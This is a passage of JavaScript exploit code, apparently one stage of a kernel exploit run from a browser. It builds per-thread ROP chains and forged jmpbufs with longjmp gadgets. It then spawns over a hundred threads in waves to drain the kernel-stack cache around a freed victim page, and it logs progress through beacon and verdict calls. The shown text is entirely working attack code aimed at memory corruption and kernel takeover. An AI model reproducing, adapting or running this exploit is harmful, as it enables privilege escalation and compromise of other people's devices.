    stage_write64(stage_view, CHILD_JMP2 + 0x18, stage.backing + CHILD_INNER);
    beacon('P12_CHILD_PARK', `jmp=0x${hex64(stage.backing + CHILD_JMP1)}|lj=0x${hex64(targets.longjmp_fn)}`);
    // Compact per-thread child chains (0x880 bytes each) live in the stage
    // regions before and after the single GPU page. Each thread gets its own
    // UC/jmpbuf/ROP stack; sharing chain 0 between children wedged child 1.
    const KSTK_CHAIN_SIZE = 0x880;
    const kstk_build_child_chain = (base) => {
      const UC = base;
      const J1 = base + 0x500;
      const J2 = base + 0x5c8;
      const OUT = base + 0x690;
      const INN = base + 0x738;
      const RSP = base + 0x7f0;
      for (let i = 0; i < uc_backup.length; i++) stage_raw[UC + i] = uc_backup[i];
      stage_write64(stage_view, UC + 0x48, kstkReadFd);
      stage_write64(stage_view, UC + 0x50, stage.backing + CHILD_BUF_OFF);
      stage_write64(stage_view, UC + 0x58, 1);
      stage_write64(stage_view, UC + 0x60, 0);
      stage_write64(stage_view, UC + 0x68, 0);
      stage_write64(stage_view, UC + 0x70, 0);
      stage_write64(stage_view, UC + 0x78, 3);
      stage_write64(stage_view, UC + 0x88, 0);
      stage_write64(stage_view, UC + 0x90, 0);
      stage_write64(stage_view, UC + 0xE0, trampoline);
      stage_write64(stage_view, UC + 0xF8, stage.backing + RSP);
      stage_write64(stage_view, UC + 0x110, 0x10000);
      for (let i = 0; i < 16; i++) stage_write64(stage_view, RSP + i * 8, targets.ret);
      stage_write64(stage_view, OUT + 0x00, targets.pop_rdi);
      stage_write64(stage_view, OUT + 0x08, stage.backing + J2);
      stage_write64(stage_view, OUT + 0x10, targets.pop_rsi);
      stage_write64(stage_view, OUT + 0x18, SIGRET_NO);
      for (let i = 0; i < 16; i++) stage_write64(stage_view, OUT + 0x20 + i * 8, targets.ret);
      stage_write64(stage_view, OUT + 0xA0, targets.longjmp_fn);
      forgeJmpbufAt(J1, targets.pop_rdi, stage.backing + OUT);
      stage_write64(stage_view, INN + 0x00, targets.pop_rdi);
      stage_write64(stage_view, INN + 0x08, stage.backing + UC);
      stage_write64(stage_view, INN + 0x10, trampoline);
      for (let i = 0; i < 17; i++) stage_write64(stage_view, INN + 0x18 + i * 8, targets.ret);
      forgeJmpbufAt(J2, targets.pop_rdi, stage.backing + INN);
      stage_write64(stage_view, J2 + 0x18, stage.backing + INN);
      return stage.backing + J1;
    };
    const kstkChildBases = [0x13000];
    const kstkChildJmp1s = [kstk_build_child_chain(0x13000)];
    for (const [segLo, segHi] of [[0x13c20, p12_map_off], [p12_map_off + 0x4000, 0x20000]]) {
      let b = (segLo + 0xf) & ~0xf;
      while (b + KSTK_CHAIN_SIZE <= segHi && kstkChildJmp1s.length < 16) {
        kstkChildBases.push(b);
        kstkChildJmp1s.push(kstk_build_child_chain(b));
        b += KSTK_CHAIN_SIZE;
      }
    }
    if (kstkChildJmp1s.length < 16) {
      verdict('KSTK_CHAIN_SPACE_FAIL|n=0x' + hex32(kstkChildJmp1s.length), 'fail');
      return;
    }
    const kstk_rebuild_chains = () => {
      for (let i = 0; i < kstkChildBases.length; i++) kstk_build_child_chain(kstkChildBases[i]);
    };
    beacon('P12_CHILD_CHAINS', `n=16|jmp0=0x${hex64(kstkChildJmp1s[0])}|jmp1=0x${hex64(kstkChildJmp1s[1])}|jmp15=0x${hex64(kstkChildJmp1s[15])}`);
    p12_frame(477, 0, KSTK_STACK_TOTAL, 3, 0x1002, -1n, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('kstk-stack-mmap');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const kstkStackL = stage_view.getUint32(RESULT_OFF, true);
    const kstkStackH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kstk-stack-mmap', `res=0x${hex32(kstkStackH)}${hex32(kstkStackL)}|len=0x${hex32(KSTK_STACK_TOTAL)}`);
    if (kstkStackH === 0xffffffff && kstkStackL === 0xffffffff) {
      verdict('KSTK_STACK_MMAP_FAIL', 'fail');
      return;
    }
    const kstk_stack_base = kstkStackL + kstkStackH * 4294967296;

    // Post-free threads will use stack slices 128..143. Prefault those 16
    // slices (512 KiB) before freeing the victim so their user-stack faults
    // cannot steal the freed page during the post-free reclaim window.
    p12_frame(203, kstk_stack_base + 128 * KSTK_STACK, 16 * KSTK_STACK, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('kstk-stack-prefault');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const kstkPfL = stage_view.getUint32(RESULT_OFF, true);
    const kstkPfH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kstk-stack-prefault', `res=0x${hex32(kstkPfH)}${hex32(kstkPfL)}`);
    if (kstkPfL !== 0 || kstkPfH !== 0) {
      verdict('KSTK_STACK_PREFAULT_FAIL|res=0x' + hex32(kstkPfH) + hex32(kstkPfL), 'fail');
      return;
    }

    // Helpers are created before the free; no closure, beacon, checkpoint or
    // diagnostic syscall is allowed between freeing the victim and wave 1.
    let kstkNextChain = 0;
    let kstkThreads = 0;
    let kstkFailLo = 0;
    let kstkFailHi = 0;
    let kstkTL = 0;
    let kstkTH = 0;
    const kstk_setup_thread = (stack_va, child_jmp1) => {
      const kstkJmp1 = child_jmp1 || kstkChildJmp1s[kstkNextChain++];
      stage_write64(stage_view, KSTK_PARAM_OFF + 0x00, targets.longjmp_fn);
      stage_write64(stage_view, KSTK_PARAM_OFF + 0x08, kstkJmp1);
      stage_write64(stage_view, KSTK_PARAM_OFF + 0x10, stack_va);
      stage_write64(stage_view, KSTK_PARAM_OFF + 0x18, KSTK_STACK);
      stage_write64(stage_view, KSTK_PARAM_OFF + 0x20, 0);
      stage_write64(stage_view, KSTK_PARAM_OFF + 0x28, 0);
      stage_write64(stage_view, KSTK_PARAM_OFF + 0x30, 0);
      p12_frame(455, stage.backing + KSTK_PARAM_OFF, 0x38, 0, 0, 0, 0);
      seed_result(RESULT_OFF);
      seed_result(SIGFAIL_OFF);
      setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    };
    const kstk_note = (n) => {
      kstkTL = stage_view.getUint32(RESULT_OFF, true);
      kstkTH = stage_view.getUint32(RESULT_OFF + 4, true);
      if (kstkTL === 0 && kstkTH === 0) kstkThreads++; else if (kstkFailLo === 0 && kstkFailHi === 0) { kstkFailLo = kstkTL; kstkFailHi = kstkTH; }
    };

    // Pre-drain wave 0 starts before the victim free; 128 live threads are
    // needed to drain the global kernel-stack cache (default cache size 128).
    kstkNextChain = 0;
    kstk_setup_thread(kstk_stack_base + 0 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(0);

    kstk_setup_thread(kstk_stack_base + 1 * KSTK_STACK);
    probePreWait('kstk-thr-new-1');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstkTL = stage_view.getUint32(RESULT_OFF, true);
    kstkTH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kstk-thr-new', `n=1|res=0x${hex32(kstkTH)}${hex32(kstkTL)}`);
    if (kstkTL === 0 && kstkTH === 0) kstkThreads++; else if (kstkFailLo === 0 && kstkFailHi === 0) { kstkFailLo = kstkTL; kstkFailHi = kstkTH; }

    kstk_setup_thread(kstk_stack_base + 2 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstkTL = stage_view.getUint32(RESULT_OFF, true);
    kstkTH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kstk-thr-new', `n=2|res=0x${hex32(kstkTH)}${hex32(kstkTL)}`);
    if (kstkTL === 0 && kstkTH === 0) kstkThreads++; else if (kstkFailLo === 0 && kstkFailHi === 0) { kstkFailLo = kstkTL; kstkFailHi = kstkTH; }

    kstk_setup_thread(kstk_stack_base + 3 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstkTL = stage_view.getUint32(RESULT_OFF, true);
    kstkTH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kstk-thr-new', `n=3|res=0x${hex32(kstkTH)}${hex32(kstkTL)}`);
    if (kstkTL === 0 && kstkTH === 0) kstkThreads++; else if (kstkFailLo === 0 && kstkFailHi === 0) { kstkFailLo = kstkTL; kstkFailHi = kstkTH; }

    kstk_setup_thread(kstk_stack_base + 4 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstkTL = stage_view.getUint32(RESULT_OFF, true);
    kstkTH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kstk-thr-new', `n=4|res=0x${hex32(kstkTH)}${hex32(kstkTL)}`);
    if (kstkTL === 0 && kstkTH === 0) kstkThreads++; else if (kstkFailLo === 0 && kstkFailHi === 0) { kstkFailLo = kstkTL; kstkFailHi = kstkTH; }

    kstk_setup_thread(kstk_stack_base + 5 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstkTL = stage_view.getUint32(RESULT_OFF, true);
    kstkTH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kstk-thr-new', `n=5|res=0x${hex32(kstkTH)}${hex32(kstkTL)}`);
    if (kstkTL === 0 && kstkTH === 0) kstkThreads++; else if (kstkFailLo === 0 && kstkFailHi === 0) { kstkFailLo = kstkTL; kstkFailHi = kstkTH; }

    kstk_setup_thread(kstk_stack_base + 6 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstkTL = stage_view.getUint32(RESULT_OFF, true);
    kstkTH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kstk-thr-new', `n=6|res=0x${hex32(kstkTH)}${hex32(kstkTL)}`);
    if (kstkTL === 0 && kstkTH === 0) kstkThreads++; else if (kstkFailLo === 0 && kstkFailHi === 0) { kstkFailLo = kstkTL; kstkFailHi = kstkTH; }

    kstk_setup_thread(kstk_stack_base + 7 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstkTL = stage_view.getUint32(RESULT_OFF, true);
    kstkTH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kstk-thr-new', `n=7|res=0x${hex32(kstkTH)}${hex32(kstkTL)}`);
    if (kstkTL === 0 && kstkTH === 0) kstkThreads++; else if (kstkFailLo === 0 && kstkFailHi === 0) { kstkFailLo = kstkTL; kstkFailHi = kstkTH; }

    kstk_setup_thread(kstk_stack_base + 8 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstkTL = stage_view.getUint32(RESULT_OFF, true);
    kstkTH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kstk-thr-new', `n=8|res=0x${hex32(kstkTH)}${hex32(kstkTL)}`);
    if (kstkTL === 0 && kstkTH === 0) kstkThreads++; else if (kstkFailLo === 0 && kstkFailHi === 0) { kstkFailLo = kstkTL; kstkFailHi = kstkTH; }

    kstk_setup_thread(kstk_stack_base + 9 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstkTL = stage_view.getUint32(RESULT_OFF, true);
    kstkTH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kstk-thr-new', `n=9|res=0x${hex32(kstkTH)}${hex32(kstkTL)}`);
    if (kstkTL === 0 && kstkTH === 0) kstkThreads++; else if (kstkFailLo === 0 && kstkFailHi === 0) { kstkFailLo = kstkTL; kstkFailHi = kstkTH; }

    kstk_setup_thread(kstk_stack_base + 10 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstkTL = stage_view.getUint32(RESULT_OFF, true);
    kstkTH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kstk-thr-new', `n=10|res=0x${hex32(kstkTH)}${hex32(kstkTL)}`);
    if (kstkTL === 0 && kstkTH === 0) kstkThreads++; else if (kstkFailLo === 0 && kstkFailHi === 0) { kstkFailLo = kstkTL; kstkFailHi = kstkTH; }

    kstk_setup_thread(kstk_stack_base + 11 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstkTL = stage_view.getUint32(RESULT_OFF, true);
    kstkTH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kstk-thr-new', `n=11|res=0x${hex32(kstkTH)}${hex32(kstkTL)}`);
    if (kstkTL === 0 && kstkTH === 0) kstkThreads++; else if (kstkFailLo === 0 && kstkFailHi === 0) { kstkFailLo = kstkTL; kstkFailHi = kstkTH; }

    kstk_setup_thread(kstk_stack_base + 12 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstkTL = stage_view.getUint32(RESULT_OFF, true);
    kstkTH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kstk-thr-new', `n=12|res=0x${hex32(kstkTH)}${hex32(kstkTL)}`);
    if (kstkTL === 0 && kstkTH === 0) kstkThreads++; else if (kstkFailLo === 0 && kstkFailHi === 0) { kstkFailLo = kstkTL; kstkFailHi = kstkTH; }

    kstk_setup_thread(kstk_stack_base + 13 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstkTL = stage_view.getUint32(RESULT_OFF, true);
    kstkTH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kstk-thr-new', `n=13|res=0x${hex32(kstkTH)}${hex32(kstkTL)}`);
    if (kstkTL === 0 && kstkTH === 0) kstkThreads++; else if (kstkFailLo === 0 && kstkFailHi === 0) { kstkFailLo = kstkTL; kstkFailHi = kstkTH; }

    kstk_setup_thread(kstk_stack_base + 14 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstkTL = stage_view.getUint32(RESULT_OFF, true);
    kstkTH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kstk-thr-new', `n=14|res=0x${hex32(kstkTH)}${hex32(kstkTL)}`);
    if (kstkTL === 0 && kstkTH === 0) kstkThreads++; else if (kstkFailLo === 0 && kstkFailHi === 0) { kstkFailLo = kstkTL; kstkFailHi = kstkTH; }

    kstk_setup_thread(kstk_stack_base + 15 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstkTL = stage_view.getUint32(RESULT_OFF, true);
    kstkTH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kstk-thr-new', `n=15|res=0x${hex32(kstkTH)}${hex32(kstkTL)}`);
    if (kstkTL === 0 && kstkTH === 0) kstkThreads++; else if (kstkFailLo === 0 && kstkFailHi === 0) { kstkFailLo = kstkTL; kstkFailHi = kstkTH; }

    // Wave 1 -> wait -> rebuild chains -> wave 2, repeat to 64 threads.
    p12_setup_wait();
    probePreWait('kstk-wave1');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    probePost('kstk-wave1', 'done');
    kstk_rebuild_chains();
    kstkNextChain = 0;

    kstk_setup_thread(kstk_stack_base + 16 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(16);
    kstk_setup_thread(kstk_stack_base + 17 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(17);
    kstk_setup_thread(kstk_stack_base + 18 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(18);
    kstk_setup_thread(kstk_stack_base + 19 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(19);
    kstk_setup_thread(kstk_stack_base + 20 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(20);
    kstk_setup_thread(kstk_stack_base + 21 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(21);
    kstk_setup_thread(kstk_stack_base + 22 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(22);
    kstk_setup_thread(kstk_stack_base + 23 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(23);
    kstk_setup_thread(kstk_stack_base + 24 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(24);
    kstk_setup_thread(kstk_stack_base + 25 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(25);
    kstk_setup_thread(kstk_stack_base + 26 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(26);
    kstk_setup_thread(kstk_stack_base + 27 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(27);
    kstk_setup_thread(kstk_stack_base + 28 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(28);
    kstk_setup_thread(kstk_stack_base + 29 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(29);
    kstk_setup_thread(kstk_stack_base + 30 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(30);
    kstk_setup_thread(kstk_stack_base + 31 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(31);

    p12_setup_wait();
    probePreWait('kstk-wave2');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    probePost('kstk-wave2', 'done');
    kstk_rebuild_chains();
    kstkNextChain = 0;

    kstk_setup_thread(kstk_stack_base + 32 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(32);
    kstk_setup_thread(kstk_stack_base + 33 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(33);
    kstk_setup_thread(kstk_stack_base + 34 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(34);
    kstk_setup_thread(kstk_stack_base + 35 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(35);
    kstk_setup_thread(kstk_stack_base + 36 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(36);
    kstk_setup_thread(kstk_stack_base + 37 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(37);
    kstk_setup_thread(kstk_stack_base + 38 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(38);
    kstk_setup_thread(kstk_stack_base + 39 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(39);
    kstk_setup_thread(kstk_stack_base + 40 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(40);
    kstk_setup_thread(kstk_stack_base + 41 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(41);
    kstk_setup_thread(kstk_stack_base + 42 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(42);
    kstk_setup_thread(kstk_stack_base + 43 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(43);
    kstk_setup_thread(kstk_stack_base + 44 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(44);
    kstk_setup_thread(kstk_stack_base + 45 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(45);
    kstk_setup_thread(kstk_stack_base + 46 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(46);
    kstk_setup_thread(kstk_stack_base + 47 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(47);

    p12_setup_wait();
    probePreWait('kstk-wave3');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    probePost('kstk-wave3', 'done');
    kstk_rebuild_chains();
    kstkNextChain = 0;

    kstk_setup_thread(kstk_stack_base + 48 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(48);
    kstk_setup_thread(kstk_stack_base + 49 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(49);
    kstk_setup_thread(kstk_stack_base + 50 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(50);
    kstk_setup_thread(kstk_stack_base + 51 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(51);
    kstk_setup_thread(kstk_stack_base + 52 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(52);
    kstk_setup_thread(kstk_stack_base + 53 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(53);
    kstk_setup_thread(kstk_stack_base + 54 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(54);
    kstk_setup_thread(kstk_stack_base + 55 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(55);
    kstk_setup_thread(kstk_stack_base + 56 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(56);
    kstk_setup_thread(kstk_stack_base + 57 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(57);
    kstk_setup_thread(kstk_stack_base + 58 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(58);
    kstk_setup_thread(kstk_stack_base + 59 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(59);
    kstk_setup_thread(kstk_stack_base + 60 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(60);
    kstk_setup_thread(kstk_stack_base + 61 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(61);
    kstk_setup_thread(kstk_stack_base + 62 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(62);
    kstk_setup_thread(kstk_stack_base + 63 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(63);

    // Wave 3 -> wait -> rebuild -> wave 4 (64..79)
    p12_setup_wait();
    probePreWait('kstk-wave4');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    probePost('kstk-wave4', 'done');
    kstk_rebuild_chains();
    kstkNextChain = 0;

    kstk_setup_thread(kstk_stack_base + 64 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(64);
    kstk_setup_thread(kstk_stack_base + 65 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(65);
    kstk_setup_thread(kstk_stack_base + 66 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(66);
    kstk_setup_thread(kstk_stack_base + 67 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(67);
    kstk_setup_thread(kstk_stack_base + 68 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(68);
    kstk_setup_thread(kstk_stack_base + 69 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(69);
    kstk_setup_thread(kstk_stack_base + 70 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(70);
    kstk_setup_thread(kstk_stack_base + 71 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(71);
    kstk_setup_thread(kstk_stack_base + 72 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(72);
    kstk_setup_thread(kstk_stack_base + 73 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(73);
    kstk_setup_thread(kstk_stack_base + 74 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(74);
    kstk_setup_thread(kstk_stack_base + 75 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(75);
    kstk_setup_thread(kstk_stack_base + 76 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(76);
    kstk_setup_thread(kstk_stack_base + 77 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(77);
    kstk_setup_thread(kstk_stack_base + 78 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(78);
    kstk_setup_thread(kstk_stack_base + 79 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(79);

    // Wave 4 -> wait -> rebuild -> wave 5 (80..95)
    p12_setup_wait();
    probePreWait('kstk-wave5');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    probePost('kstk-wave5', 'done');
    kstk_rebuild_chains();
    kstkNextChain = 0;

    kstk_setup_thread(kstk_stack_base + 80 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(80);
    kstk_setup_thread(kstk_stack_base + 81 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(81);
    kstk_setup_thread(kstk_stack_base + 82 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(82);
    kstk_setup_thread(kstk_stack_base + 83 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(83);
    kstk_setup_thread(kstk_stack_base + 84 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(84);
    kstk_setup_thread(kstk_stack_base + 85 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(85);
    kstk_setup_thread(kstk_stack_base + 86 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(86);
    kstk_setup_thread(kstk_stack_base + 87 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(87);
    kstk_setup_thread(kstk_stack_base + 88 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(88);
    kstk_setup_thread(kstk_stack_base + 89 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(89);
    kstk_setup_thread(kstk_stack_base + 90 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(90);
    kstk_setup_thread(kstk_stack_base + 91 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(91);
    kstk_setup_thread(kstk_stack_base + 92 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(92);
    kstk_setup_thread(kstk_stack_base + 93 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(93);
    kstk_setup_thread(kstk_stack_base + 94 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(94);
    kstk_setup_thread(kstk_stack_base + 95 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(95);

    // Wave 5 -> wait -> rebuild -> wave 6 (96..111)
    p12_setup_wait();
    probePreWait('kstk-wave6');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    probePost('kstk-wave6', 'done');
    kstk_rebuild_chains();
    kstkNextChain = 0;

    kstk_setup_thread(kstk_stack_base + 96 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(96);
    kstk_setup_thread(kstk_stack_base + 97 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(97);
    kstk_setup_thread(kstk_stack_base + 98 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(98);
    kstk_setup_thread(kstk_stack_base + 99 * KSTK_STACK);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    kstk_note(99);
